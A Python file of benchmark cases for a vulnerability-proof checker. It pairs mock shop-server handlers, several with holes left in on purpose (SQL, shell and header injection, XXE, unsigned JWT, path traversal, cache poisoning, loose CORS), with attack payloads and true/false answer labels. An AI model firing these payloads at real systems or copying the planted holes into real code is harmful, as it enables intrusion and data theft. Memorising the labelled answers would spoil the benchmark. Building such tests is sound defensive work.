"""
A third set of claims with a known answer, for the proof benchmark
(`app.bench.proofing`).

Like `app.bench.proof_cases_independent` it was written without looking at
how the gate decides and without running it. It has more applications whose
answers change on their own: background jobs, shared limits, caches, servers
that differ.
"""

import asyncio
import base64
import hashlib
import hmac
import json
import posixpath
import re
import sqlite3

from typing import Any, Dict, List, Optional, Tuple

from aiohttp import web

from app.bench.proof_cases import get, page, plain, proof, slower, status, word
from app.bench.proof_cases_independent import CALLBACK, escaped, fields_of, form, mark, noisy, post
from app.bench.proofing import Outside, ProofCase
from app.bench.serving import BODY_TEXT, Handler, Served


SECRET = b'example-signing-key'


def packed(data: Any) -> str:
    return base64.urlsafe_b64encode(json.dumps(data).encode()).decode().rstrip('=')


def unpacked(part: str) -> Dict[str, Any]:
    try:
        data = json.loads(base64.urlsafe_b64decode(part + '=' * (-len(part) % 4)))

    except ValueError:
        return {}

    return data if isinstance(data, dict) else {}


def ticket(algorithm: str, signature: str = '') -> str:
    """
    A token that says its bearer is an administrator.
    """

    return f'{packed({"alg": algorithm, "typ": "JWT"})}.{packed({"sub": "7", "role": "admin"})}.{signature}'


def signed(token: str) -> bool:
    head, _, signature = token.rpartition('.')
    right = base64.urlsafe_b64encode(hmac.new(SECRET, head.encode(), hashlib.sha256).digest()).decode().rstrip('=')

    return hmac.compare_digest(signature, right)


def bearer(request: web.Request) -> str:
    return request.headers.get('Authorization', '').removeprefix('Bearer ')


def asked(request: web.Request) -> str:
    """
    The query of a GraphQL request.
    """

    return str(fields_of(request).get('query', ''))


def refund_desk(_outside: Outside) -> Handler:
    """
    A job approves small refunds shortly after they come in. The customer's
    own approval is taken note of and has no effect.
    """

    asked_at: Dict[str, Tuple[int, int]] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        parts = request.path.strip('/').split('/')

        if 'session' not in request.cookies:
            return web.json_response({'error': 'sign in first'}, status=401)

        if request.method == 'POST' and len(parts) == 2:
            number = str(2000 + served.count())
            asked_at[number] = (int(fields_of(request).get('amount', 0)), served.count())

            return web.json_response({'id': number, 'state': 'pending'}, status=201)

        number = parts[2] if len(parts) > 2 else ''
        amount, since = asked_at.get(number, (900, 0) if number == '1001' else (0, 0))

        if not amount:
            return web.json_response({'error': 'no such refund'}, status=404)

        if request.method == 'POST':
            return web.json_response({'message': 'Thank you, we will look at it', 'request': mark(served)}, status=202)

        done = amount <= 50 and served.count() - since >= 2

        return web.json_response({'id': number, 'amount': amount, 'state': 'approved' if done else 'pending', 'request': mark(served)})

    return answer


def shared_limit(_outside: Outside) -> Handler:
    """
    All visitors share one limit on sign-ins, so whether there is room
    depends on what the others do. No header plays a part.
    """

    room = [True, False, True, False, False, True, False, True, True, False]

    def answer(served: Served, _request: web.Request) -> web.Response:
        if not room[(served.count() - 1) % len(room)]:
            return web.json_response({'error': 'too many attempts, try later', 'request': mark(served)}, status=429)

        return web.json_response({'error': 'wrong password', 'request': mark(served)}, status=401)

    return answer


def rendered_once(_outside: Outside) -> Handler:
    """
    A page rendered afresh ends in a comment about the rendering, which the
    cache leaves out. The plain list is always in the cache.
    """

    kept: Dict[str, int] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        fresh = request.path_qs != '/products' and served.count() - kept.get(request.path_qs, -9) > 6

        if fresh:
            kept[request.path_qs] = served.count()

        comment = '<!-- rendered by web-03.internal, template /srv/shop/views/list.tpl -->' if fresh else ''

        return page(f'<html><body><h1>Products</h1><ul><li>Garden chair</li><li>Lamp</li></ul>{comment}</body></html>', X_Cache='MISS' if fresh else 'HIT')

    return answer


def lost_database(_outside: Outside) -> Handler:
    """
    One of the servers has lost its database and fails whatever is asked.
    """

    lost = [True, False, False, True, False, True, False, False, True, False, False]

    def answer(served: Served, _request: web.Request) -> web.Response:
        if lost[(served.count() - 1) % len(lost)]:
            return noisy(served, '<h1>Error</h1><p>SQLSTATE[HY000]: General error while running the query</p>', 500)

        return noisy(served, '<h1>Opening hours</h1><p>Monday to Friday, 9 to 18</p>')

    return answer


def payment_events(outside: Outside) -> Handler:
    """
    An event with a wrong signature is dropped, and the address it names is
    told about that. Without a signature it is no event at all.
    """

    orders = {'12': 'open'}

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.method == 'GET':
            return web.json_response({'order': '12', 'state': orders['12']})

        given = request.headers.get('X-Signature')

        if given is None:
            return web.json_response({'error': 'malformed event'}, status=400)

        text = request.get(BODY_TEXT, '')
        event = fields_of(request)

        if hmac.compare_digest(given.encode(), hmac.new(SECRET, text.encode(), hashlib.sha256).hexdigest().encode()):
            orders[str(event.get('order'))] = 'paid'

        elif 'callbacks.test' in str(event.get('notify_url', '')):
            outside.call_back(0.25)

        return web.json_response({'received': True, 'request': mark(served)})

    return answer


def careful_cache(_outside: Outside) -> Handler:
    """
    The page takes its own address from X-Forwarded-Host, but an answer to
    a request with that header is never kept.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        host = request.headers.get('X-Forwarded-Host')
        address = escaped(host or 'shop.test')
        kept = {'X_Cache': 'BYPASS', 'Cache_Control': 'private, no-store'} if host else {'X_Cache': 'HIT', 'Cache_Control': 'public, max-age=600', 'Age': str(served.count() * 3)}

        return page(f'<html><head><script src="https://{address}/static/shop.js"></script></head><body><h1>Garden shop</h1></body></html>', **kept)

    return answer


def tarpit(_outside: Outside) -> Handler:
    """
    A filter in front holds up anything that looks like an attack. The
    parcel number itself is compared with a list.
    """

    pauses = [0.03, 0.12, 0.06, 0.18]

    async def answer(served: Served, request: web.Request) -> web.Response:
        number = request.query.get('no', '')
        suspicious = re.search(r"(?i)['\";]|--|\b(select|waitfor|sleep|union)\b", number)
        await asyncio.sleep(pauses[served.count() % len(pauses)] + (0.9 if suspicious else 0))

        return noisy(served, '<p>Your parcel is on its way</p>' if number == '4411' else '<p>We do not know this parcel</p>')

    return answer


def guarded_mutation(_outside: Outside) -> Handler:
    """
    A refused mutation answers 200 with nothing in its place and the reason
    under errors, as GraphQL does.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        name = re.search(r'mutation\s*\{\s*(\w+)', asked(request))
        extra = {'extensions': {'request': mark(served)}}

        if name is None or name.group(1) != 'deleteUser':
            return web.json_response({'errors': [{'message': 'Cannot query this field on type Mutation'}], **extra}, status=400)

        return web.json_response({'data': {'deleteUser': None}, 'errors': [{'message': 'You may not do this', 'path': ['deleteUser']}], **extra})

    return answer


def token_reader(request: web.Request) -> web.Response:
    """
    One address shows what a token says, whoever signed it; the others
    check the signature.
    """

    token = bearer(request)
    says = unpacked(token.split('.')[1]) if token.count('.') == 2 else {}

    if request.path == '/api/token/inspect':
        return web.json_response({'claims': says, 'valid': signed(token)}) if says else web.json_response({'error': 'not a token'}, status=400)

    if not signed(token) or says.get('role') != 'admin':
        return web.json_response({'error': 'unauthorized'}, status=401)

    return web.json_response({'users': ['ann@shop.test', 'ben@shop.test']})


def shared_folder(_outside: Outside) -> Handler:
    """
    Customer 8 has shared document 31 with customer 7, and only that one.
    """

    readers = {'31': {'8', '7'}, '32': {'8'}, '33': {'8'}}

    def answer(served: Served, request: web.Request) -> web.Response:
        number = posixpath.basename(request.path)

        if request.cookies.get('session') not in readers.get(number, set()):
            return noisy(served, '<p>You have no access to this document</p>', 403)

        return noisy(served, f'<h1>Document {number}</h1><p>Owner: customer8</p><p>Offer for the garden house</p>')

    return answer


def back_to_start(request: web.Request) -> web.Response:
    """
    An address that does not exist leads back to the customer's start page.
    """

    if 'session' not in request.cookies:
        return page('Sign in', 401)

    if request.path == '/':
        return page('<h1>Dashboard</h1><p>Orders: 3</p><p>Messages: 1</p>')

    if request.path.rstrip('/') == '/admin':
        return page('Staff only', 403)

    return web.Response(status=302, headers={'Location': '/'})


def single_page(request: web.Request) -> web.Response:
    """
    Every unknown address gets the front page, whose settings are public.
    """

    if request.path == '/robots.txt':
        return web.Response(text='User-agent: *\nDisallow: /basket\n')

    return page('<!doctype html><html><head><script>window.settings = {API_KEY: "public-map-widget", API_URL: "/api"}</script></head><body><div id="app"></div></body></html>')


def nested_invoice(_outside: Outside) -> Handler:
    """
    Reading a customer checks who asks; reading one through an invoice
    does not.
    """

    people = {'7': 'ann@shop.test', '8': 'ben@shop.test'}

    def answer(served: Served, request: web.Request) -> web.Response:
        who = request.cookies.get('session')
        extra = {'extensions': {'request': mark(served), 'cost': 3 + served.count() % 4}}
        wanted = re.search(r'(invoice|customer)\(id:\s*(\d+)\)', asked(request))

        if who is None or wanted is None:
            return web.json_response({'errors': [{'message': 'bad request'}], **extra})

        kind, number = wanted.groups()
        customer = {'email': people.get(number)}

        if kind == 'customer' and number != who:
            return web.json_response({'data': {'customer': None}, 'errors': [{'message': 'forbidden'}], **extra})

        return web.json_response({'data': {kind: customer if kind == 'customer' else {'total': 90, 'customer': customer}}, **extra})

    return answer


def news_archive(_outside: Outside) -> Handler:
    """
    Puts the number of the article into the SQL as it comes.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        database = sqlite3.connect(':memory:')

        try:
            database.executescript("""
                CREATE TABLE news (id INTEGER, title TEXT);
                CREATE TABLE staff (name TEXT);
                INSERT INTO news VALUES (1, 'New lamps are in');
                INSERT INTO staff VALUES ('Maya Manager');
            """)
            rows = database.execute(f'SELECT title FROM news WHERE id = {request.query.get("id", "0")}').fetchall()

        except sqlite3.Error:
            return noisy(served, '<p>Something went wrong</p>', 500)

        finally:
            database.close()

        return noisy(served, ''.join(f'<h2>{row[0]}</h2>' for row in rows) or '<p>No such article</p>')

    return answer


def picture_tool(_outside: Outside) -> Handler:
    """
    Runs `convert -resize <size>` in a shell and waits for it.
    """

    pauses = [0.04, 0.22, 0.08, 0.13, 0.02]

    async def answer(served: Served, request: web.Request) -> web.Response:
        commands = re.split(r'[;|&\n]+', f'convert -resize {form(request).get("size", "")}')
        waits = [float(found.group(1)) for command in commands[1:] if (found := re.match(r'\s*sleep (\d(?:\.\d+)?)', command))]
        await asyncio.sleep(pauses[served.count() % len(pauses)] + min(sum(waits), 0.95))

        return web.json_response({'state': 'converted', 'file': f'{mark(served)}.png'})

    return answer


def catalogue_import(outside: Outside) -> Handler:
    """
    The parser fetches external entities that the document uses.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        text = request.get(BODY_TEXT, '')
        entity = re.search(r'<!ENTITY\s+(\w+)\s+SYSTEM\s+"([^"]+)"', text)

        if entity and f'&{entity.group(1)};' in text and 'callbacks.test' in entity.group(2):
            outside.call_back([0.1, 0.35, 0.2][served.count() % 3])

        return web.json_response({'state': 'queued', 'job': mark(served)}, status=202)

    return answer


def careless_cache(_outside: Outside) -> Handler:
    """
    Pages are kept by their address, with the X-Forwarded-Host of whoever
    asked first. A visitor may ask for a fresh one.
    """

    kept: Dict[str, str] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        hit = request.path_qs in kept and request.headers.get('Cache-Control') != 'no-cache'

        if not hit:
            kept[request.path_qs] = escaped(request.headers.get('X-Forwarded-Host', 'shop.test'))

        text = f'<html><head><script src="https://{kept[request.path_qs]}/static/shop.js"></script></head><body><h1>Garden shop</h1></body></html>'

        return page(text, X_Cache='HIT' if hit else 'MISS', X_Request_Id=mark(served))

    return answer


def mail_templates(_outside: Outside) -> Handler:
    """
    Takes `../` out of the name once, which leaves what it was hidden in.
    """

    files = {
        '/srv/shop/templates/mail/welcome.txt': 'Hello {name}, welcome to the shop.\n',
        '/srv/shop/config/shop.ini':            '[database]\ndatabase_user = shop\ndatabase_password = example-only\n',
    }

    def answer(served: Served, request: web.Request) -> web.Response:
        name = str(fields_of(request).get('name', '')).replace('../', '')
        text = files.get(posixpath.normpath(f'/srv/shop/templates/mail/{name}'))

        if text is None:
            return web.json_response({'error': 'no such template', 'request': mark(served)}, status=404)

        return web.json_response({'template': text, 'request': mark(served)})

    return answer


def unsigned_welcome(_outside: Outside) -> Handler:
    """
    Believes a token that says it needs no signature.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        token = bearer(request)
        parts = token.split('.')
        trusted = len(parts) == 3 and (unpacked(parts[0]).get('alg') == 'none' or signed(token))

        if not trusted or unpacked(parts[1]).get('role') != 'admin':
            return web.json_response({'error': 'unauthorized', 'request': mark(served)}, status=401)

        return web.json_response({'customers': [{'email': 'ben@shop.test', 'orders': 4}], 'request': mark(served), 'online': 10 + served.count() % 5})

    return answer


def language_choice(_outside: Outside) -> Handler:
    """
    Writes the language into a header without looking for line breaks.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        first, *others = request.query.get('to', 'en').split('\r\n')
        added = dict(line.split(': ', 1) for line in others if ': ' in line)

        return web.Response(status=302, headers={'Location': '/', 'Content-Language': first, 'X-Request-Id': mark(served), **added})

    return answer


def coupon_box(_outside: Outside) -> Handler:
    """
    Remembers that SUMMER5 was used, and forgets to for WELCOME10.
    """

    baskets: Dict[str, List[str]] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.path == '/api/baskets':
            baskets[mark(served)] = []

            return web.json_response({'basket': list(baskets)[-1], 'total': 240}, status=201)

        fields = fields_of(request)
        used: Optional[List[str]] = baskets.get(str(fields.get('basket')))
        code = str(fields.get('code'))

        if used is None or code not in {'WELCOME10', 'SUMMER5'}:
            return web.json_response({'error': 'unknown basket or coupon'}, status=404)

        if code == 'SUMMER5' and code in used:
            return web.json_response({'error': 'this coupon was already used', 'request': mark(served)}, status=409)

        used.append(code)
        total = max(0, 240 - sum(10 if item == 'WELCOME10' else 5 for item in used))

        return web.json_response({'coupon': code, 'result': 'discount added', 'total': total, 'request': mark(served)})

    return answer


def staff_list(_outside: Outside) -> Handler:
    """
    The role is checked for GET alone; the page answers POST as well.
    """

    rows = ['ann@shop.test', 'ben@shop.test', 'eva@shop.test']

    def answer(served: Served, request: web.Request) -> web.Response:
        if 'session' not in request.cookies:
            return noisy(served, 'Sign in', 401)

        if request.method == 'GET':
            return noisy(served, '<p>Staff only</p>', 403)

        first = served.count() % len(rows)

        return noisy(served, f'<h1>Users</h1><ul>{"".join(f"<li>{row}</li>" for row in rows[first:] + rows[:first])}</ul>')

    return answer


def open_profile(_outside: Outside) -> Handler:
    """
    Stores every field of a change, whether or not the form has it.
    """

    profiles: Dict[str, Dict[str, Any]] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        who = request.cookies.get('session')

        if who is None:
            return web.json_response({'error': 'sign in first'}, status=401)

        profile = profiles.setdefault(who, {'id': who, 'nickname': f'customer{who}', 'credit_limit': 100})

        if request.method == 'PATCH':
            profile.update(fields_of(request))

            return web.json_response({'state': 'saved', 'request': mark(served)})

        return web.json_response({**profile, 'request': mark(served), 'visits': served.count()})

    return answer


def half_checked_origin(_outside: Outside) -> Handler:
    """
    An origin is trusted when it begins like our own.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        origin = request.headers.get('Origin', '')
        trusted = origin.startswith('https://shop.test')
        headers = {'Vary': 'Origin', **({'Access-Control-Allow-Origin': origin, 'Access-Control-Allow-Credentials': 'true'} if trusted else {})}

        if 'session' not in request.cookies:
            return web.json_response({'error': 'sign in first'}, status=401, headers=headers)

        return web.json_response({'address': '4 Garden Lane', 'request': mark(served)}, headers=headers)

    return answer


XML = {'Content-Type': 'application/xml'}


CASES: Tuple[ProofCase, ...] = (
    ProofCase(
        'approved-by-a-job', 'A customer approves their own refund', False, 'A job approves every small refund a moment later; the call of the customer does nothing. The refund in the control is a large one.',
        proof(
            get('/api/refunds/{{refund}}', account='7'), get('/api/refunds/1001', account='7'), status(200), word('"state": "approved"'),
            steps=[
                {'request': post('/api/refunds', account='7', body_json={'order': 3, 'amount': 20}), 'extractors': [{'name': 'refund', 'type': 'json', 'json_path': ['id']}]},
                {'request': post('/api/refunds/{{refund}}/approve', account='7', body_json={'state': 'approved'})},
            ],
        ), refund_desk,
    ),
    ProofCase(
        'room-in-the-limit', 'X-Forwarded-For gets around the limit on sign-in attempts', False, 'The limit is shared by all visitors and has room now and then; the header is ignored.',
        proof(
            post('/api/login', account='none', headers={'X-Forwarded-For': '203.0.113.77'}, body_json={'user': 'ann', 'password': 'guess-1'}), post('/api/login', account='none', body_json={'user': 'ann', 'password': 'guess-1'}),
            status(401), word('wrong password'),
        ), shared_limit,
    ),
    ProofCase(
        'fresh-from-the-kitchen', 'The debug parameter switches on output about the server', False, 'Any page that is not in the cache yet has the comment; the parameter only makes the address a new one.',
        proof(get('/products?debug=1'), get('/products'), status(200), word('web-03.internal')), rendered_once,
    ),
    ProofCase(
        'server-without-database', 'The town parameter is open to SQL injection', False, 'One of the servers behind the address has lost its database and gives this error for any request.',
        proof(get('/hours?town=Batumi%27'), get('/hours?town=Batumi'), status(500), word('SQLSTATE')), lost_database,
    ),
    ProofCase(
        'told-about-the-failure', 'Payment events are processed without checking the signature', False, 'The call is the notice that the event was dropped for its signature; the order stays open.',
        proof(
            post('/hooks/payment', account='none', headers={'X-Signature': '0' * 64}, body_json={'event': 'paid', 'order': '12', 'notify_url': CALLBACK}),
            post('/hooks/payment', account='none', body_json={'event': 'paid', 'order': '12', 'notify_url': CALLBACK}), {'type': 'callback', 'callback': '$token'},
        ), payment_events,
    ),
    ProofCase(
        'only-for-the-sender', 'X-Forwarded-Host poisons the cached front page for all visitors', False, 'Only the answer to the sender has the address; answers to requests with the header are not kept.',
        proof(get('/', account='none', headers={'X-Forwarded-Host': 'attacker.test'}), get('/', account='none'), status(200), word('https://attacker.test/static/shop.js')), careful_cache,
    ),
    ProofCase(
        'held-up-at-the-door', 'The parcel number runs WAITFOR DELAY', False, 'A filter holds up everything that looks like an attack for the same time; no query is involved.',
        proof(get('/track?no=4411%27%3BWAITFOR%20DELAY%20%270:0:1%27--'), get('/track?no=4411'), slower(0.8)), tarpit,
    ),
    ProofCase(
        'nothing-deleted', 'A customer deletes other users with a GraphQL mutation', False, 'The mutation is refused: its result is null and the reason stands under errors. The control names one that does not exist.',
        proof(
            post('/graphql', account='7', body_json={'query': 'mutation { deleteUser(id: 8) { id } }'}), post('/graphql', account='7', body_json={'query': 'mutation { removeAccount(id: 8) { id } }'}),
            status(200), word('"deleteUser"'),
        ), guarded_mutation,
    ),
    ProofCase(
        'reads-any-token', 'The API accepts unsigned tokens, so anybody can be an administrator', False, 'This address only shows what a token says, and that it is not valid; the others refuse it.',
        proof(
            get('/api/token/inspect', account='none', headers={'Authorization': f'Bearer {ticket("none")}'}), get('/api/token/inspect', account='none', headers={'Authorization': 'Bearer not-a-token'}),
            status(200), word('"role": "admin"'),
        ), plain(token_reader),
    ),
    ProofCase(
        'shared-on-purpose', 'Documents of other customers can be read by their number', False, 'The owner has shared this document with the account; the others are refused.',
        proof(get('/documents/31', account='7'), get('/documents/31', account='9'), status(200), word('Owner: customer8')), shared_folder,
    ),
    ProofCase(
        'own-dashboard', 'A customer opens the staff area with a semicolon in the path', False, 'The address does not exist and leads back to the start page, which every customer has.',
        proof(get('/admin..;/', account='7', follow_redirects=True), get('/admin', account='7', follow_redirects=True), status(200), word('<h1>Dashboard</h1>')), plain(back_to_start),
    ),
    ProofCase(
        'front-page-for-all', 'The .env file with the keys of the server can be downloaded', False, 'Every unknown address gives the front page, which names a public key for the map.',
        proof(get('/.env', account='none'), get('/robots.txt', account='none'), status(200), word('API_KEY')), plain(single_page),
    ),
    ProofCase(
        'through-the-invoice', 'A customer reads the address of another through an invoice', True, 'The customer is checked when asked for directly and not when reached through the invoice.',
        proof(
            post('/graphql', account='7', body_json={'query': '{ invoice(id: 8) { total customer { email } } }'}), post('/graphql', account='7', body_json={'query': '{ customer(id: 8) { email } }'}),
            status(200), word('ben@shop.test'),
        ), nested_invoice,
    ),
    ProofCase(
        'second-table', 'The id of an article reads other tables', True, 'A UNION brings the names of the staff; with a condition that is never true it brings nothing.',
        proof(get('/news?id=0%20UNION%20SELECT%20name%20FROM%20staff'), get('/news?id=0%20UNION%20SELECT%20name%20FROM%20staff%20WHERE%201=2'), status(200), word('Maya Manager')), news_archive,
    ),
    ProofCase(
        'waits-in-the-shell', 'The size of a picture runs shell commands', True, 'The shell sleeps as long as it is told, on top of an uneven latency.',
        proof(post('/api/pictures', body_form={'size': '800x600; sleep 0.95'}), post('/api/pictures', body_form={'size': '800x600; sleep 0'}), slower(0.9)), picture_tool,
    ),
    ProofCase(
        'entity-fetched', 'The catalogue import fetches external entities', True, 'The parser calls the address of an entity; the same address as text is left alone.',
        proof(
            post('/catalogue', headers=XML, body=f'<?xml version="1.0"?><!DOCTYPE c [<!ENTITY e SYSTEM "{CALLBACK}">]><c>&e;</c>'), post('/catalogue', headers=XML, body=f'<?xml version="1.0"?><c>{CALLBACK}</c>'),
            {'type': 'callback', 'callback': '$token'},
        ), catalogue_import,
    ),
    ProofCase(
        'kept-for-the-next', 'X-Forwarded-Host poisons cached pages for other visitors', True, 'The next visitor, without the header, gets the page with the foreign script. Another address is not affected.',
        proof(
            get('/?ref=phm-a', account='none'), get('/?ref=phm-b', account='none'), status(200), word('https://attacker.test/static/shop.js'),
            steps=[{'request': get('/?ref=phm-a', account='none', headers={'X-Forwarded-Host': 'attacker.test', 'Cache-Control': 'no-cache'})}],
        ), careless_cache,
    ),
    ProofCase(
        'filtered-once', 'The template name reads files outside the templates', True, 'The filter takes `../` out once, so a doubled one becomes a plain one; the plain one is stopped.',
        proof(
            post('/api/templates', account='7', body_json={'name': '....//....//config/shop.ini'}), post('/api/templates', account='7', body_json={'name': '../../config/shop.ini'}),
            status(200), word('database_password'),
        ), mail_templates,
    ),
    ProofCase(
        'no-signature-needed', 'An unsigned token opens the customer list', True, 'A token with the algorithm none is believed; the same claims with a wrong signature are refused.',
        proof(
            get('/api/customers', account='none', headers={'Authorization': f'Bearer {ticket("none")}'}), get('/api/customers', account='none', headers={'Authorization': f'Bearer {ticket("HS256", "d3Jvbmc")}'}),
            status(200), word('ben@shop.test'),
        ), unsigned_welcome,
    ),
    ProofCase(
        'header-of-choice', 'The to parameter adds headers to the answer', True, 'A line break in the value starts a header of its own.',
        proof(get('/language?to=en%0d%0aX-Planted:%20phm7713'), get('/language?to=en'), {'type': 'regex', 'regex': [r'(?i)x-planted\W{1,6}phm7713'], 'part': 'header'}), language_choice,
    ),
    ProofCase(
        'coupon-again', 'The welcome coupon can be used more than once on a basket', True, 'It is added again each time; the other coupon is refused the second time.',
        proof(
            post('/api/coupons', account='7', body_json={'basket': '{{basket}}', 'code': 'WELCOME10'}), post('/api/coupons', account='7', body_json={'basket': '{{basket}}', 'code': 'SUMMER5'}),
            status(200), word('discount added'),
            steps=[
                {'request': post('/api/baskets', account='7', body_json={'item': 'chair'}), 'extractors': [{'name': 'basket', 'type': 'json', 'json_path': ['basket']}]},
                {'request': post('/api/coupons', account='7', body_json={'basket': '{{basket}}', 'code': 'WELCOME10'})},
                {'request': post('/api/coupons', account='7', body_json={'basket': '{{basket}}', 'code': 'SUMMER5'})},
            ],
        ), coupon_box,
    ),
    ProofCase(
        'other-method', 'A customer lists all users by asking with POST', True, 'The role is checked for GET only.',
        proof(post('/admin/users', account='7', body_form={'page': '1'}), get('/admin/users', account='7'), status(200), word('ben@shop.test', 'eva@shop.test')), staff_list,
    ),
    ProofCase(
        'own-credit', 'A customer sets their own credit limit', True, 'The change of the profile stores a field the form does not have, and it is still there afterwards.',
        proof(
            get('/api/profile', account='7'), get('/api/profile', account='8'), status(200), word('"credit_limit": 9000'),
            steps=[{'request': {'method': 'PATCH', 'url': '$base/api/profile', 'account': '7', 'body_json': {'nickname': 'ann', 'credit_limit': 9000}}}],
        ), open_profile,
    ),
    ProofCase(
        'begins-like-ours', 'A site whose name begins like the shop reads the address of a visitor', True, 'Only the beginning of the origin is compared; an origin that begins otherwise is not allowed.',
        proof(
            get('/api/address', account='7', headers={'Origin': 'https://shop.test.attacker.test'}), get('/api/address', account='7', headers={'Origin': 'https://attacker.test'}), status(200), word('4 Garden Lane'),
            word('https://shop.test.attacker.test', part='header'), {'type': 'regex', 'regex': [r'(?i)allow-credentials\W{1,6}true'], 'part': 'header'},
        ), half_checked_origin,
    ),
)
